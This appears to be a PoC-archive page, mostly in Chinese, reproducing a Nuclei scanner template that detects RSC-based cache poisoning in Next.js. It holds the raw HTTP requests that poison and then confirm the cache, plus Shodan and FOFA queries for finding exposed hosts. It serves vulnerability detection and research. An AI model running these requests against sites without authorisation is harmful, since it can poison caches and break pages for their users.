---
title: 'nextjs-rsc-cache: Next.js - Cache Poisoning'
cve: ''
severity: 高危
type: ''
vendor: vercel
product: Next.js
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nextjs/nextjs-rsc-cache.yaml
biupoc_url: https://poc.biu.life/ti/WfjJyRxXmd3XRmk5ESzNrp-f-pfb3OUNdexxmJUzNVCYWIf8Y8a-1Yyzbnxci_3UFFW1gYafRuD25mItOPui
references:
- https://zeropath.com/blog/nextjs-cache-poisoning-cve-2025-49826
- https://zhero-web-sec.github.io/research-and-things/nextjs-and-cache-poisoning-a-quest-for-the-black-hole
- https://github.com/advisories/GHSA-gp8f-8m3g-qvj9
- https://zhero-web-sec.github.io/research-and-things/nextjs-cache-and-chains-the-stale-elixir
- https://github.com/vercel/next.js/discussions/59167
- https://www.tenable.com/plugins/was/114770
- https://medium.com/@zher0/next-js-and-cache-poisoning-a-quest-for-the-black-hole-1ae634170a1e
- https://advisories.gitlab.com/pkg/npm/next/CVE-2024-46982/
- https://siembiot.eu/cyber-security-news/next-js-cache-poisoning-vulnerability-let-attackers-trigger-dos-condition/45767
- https://nextjs.org/blog/composable-caching
- https://github.com/projectdiscovery/nuclei-templates/issues/11473
- https://www.webasha.com/blog/what-is-the-nextjs-cache-poisoning-vulnerability-cve-2025-49826-and-how-does-it-lead-to-denial-of-service-dos-attacks
- https://www.cybersecurity-help.cz/vdb/SB2025070417
- https://aisafe.io/blog/csp2xss-nextjs-vulnerability
- https://vercel.com/changelog/cve-2025-49005
- https://github.com/vercel/next.js/security/advisories/GHSA-r2fc-ccr8-96c4
---

# nextjs-rsc-cache: Next.js - Cache Poisoning

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WfjJyRxXmd3XRmk5ESzNrp-f-pfb3OUNdexxmJUzNVCYWIf8Y8a-1Yyzbnxci_3UFFW1gYafRuD25mItOPui) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Next.js
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Next.js is vulnerable to Cache Poisoning using RSC.

## PoC

```yaml
id: nextjs-rsc-cache

info:
  name: Next.js - Cache Poisoning
  author: DhiyaneshDk
  severity: high
  description: |
     Next.js is vulnerable to Cache Poisoning using RSC.
  reference:
    - https://zhero-web-sec.github.io/research-and-things/nextjs-and-cache-poisoning-a-quest-for-the-black-hole
  metadata:
    verified: true
    vendor: vercel
    product: next.js
    framework: node.js
    shodan-query:
      - http.html:"/_next/static"
      - cpe:"cpe:2.3:a:zeit:next.js"
    fofa-query: body="/_next/static"
  tags: nextjs,cache,vuln

variables:
  rand: "{{rand_text_numeric(5)}}"

http:
  - raw:
      - |
        GET /?cb={{rand}} HTTP/1.1
        Host: {{Hostname}}
        Priority: u=1
        Rsc: 1

      - |
        @timeout: 10s
        GET /?cb={{rand}} HTTP/1.1
        Host: {{Hostname}}
        Priority: u=1
        Rsc: 1

      - |
        @timeout: 10s
        GET /?cb={{rand}} HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "status_code_2 == 200 && contains(content_type_2, 'text/x-component') && !contains(cache_control_2, 'no-cache') && !contains(pragma_2, 'no-cache')"
          - "status_code_3 == 200 && contains(content_type_3, 'text/x-component') && !contains(cache_control_3, 'no-cache') && !contains(pragma_3, 'no-cache')"
        condition: and
# digest: 4b0a00483046022100ceb7f9247a0d0473b9979d3e4acaa67e60e87c1b91da2488a05edee065fde1040221009d13a9401fd500b10d0c51aefb5b9451d93839f031cc6e0f91deb5745ffe52fa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nextjs-rsc-cache-next-js-cache-poisoning.yaml`](../../pocs/2025/2025_nextjs-rsc-cache-next-js-cache-poisoning.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nextjs/nextjs-rsc-cache.yaml
- https://zeropath.com/blog/nextjs-cache-poisoning-cve-2025-49826
- https://zhero-web-sec.github.io/research-and-things/nextjs-and-cache-poisoning-a-quest-for-the-black-hole
- https://github.com/advisories/GHSA-gp8f-8m3g-qvj9
- https://zhero-web-sec.github.io/research-and-things/nextjs-cache-and-chains-the-stale-elixir
- https://github.com/vercel/next.js/discussions/59167
- https://www.tenable.com/plugins/was/114770
- https://medium.com/@zher0/next-js-and-cache-poisoning-a-quest-for-the-black-hole-1ae634170a1e
- https://advisories.gitlab.com/pkg/npm/next/CVE-2024-46982/
- https://siembiot.eu/cyber-security-news/next-js-cache-poisoning-vulnerability-let-attackers-trigger-dos-condition/45767
- https://nextjs.org/blog/composable-caching
- https://github.com/projectdiscovery/nuclei-templates/issues/11473
- https://www.webasha.com/blog/what-is-the-nextjs-cache-poisoning-vulnerability-cve-2025-49826-and-how-does-it-lead-to-denial-of-service-dos-attacks
- https://www.cybersecurity-help.cz/vdb/SB2025070417
- https://aisafe.io/blog/csp2xss-nextjs-vulnerability
- https://vercel.com/changelog/cve-2025-49005
- https://github.com/vercel/next.js/security/advisories/GHSA-r2fc-ccr8-96c4
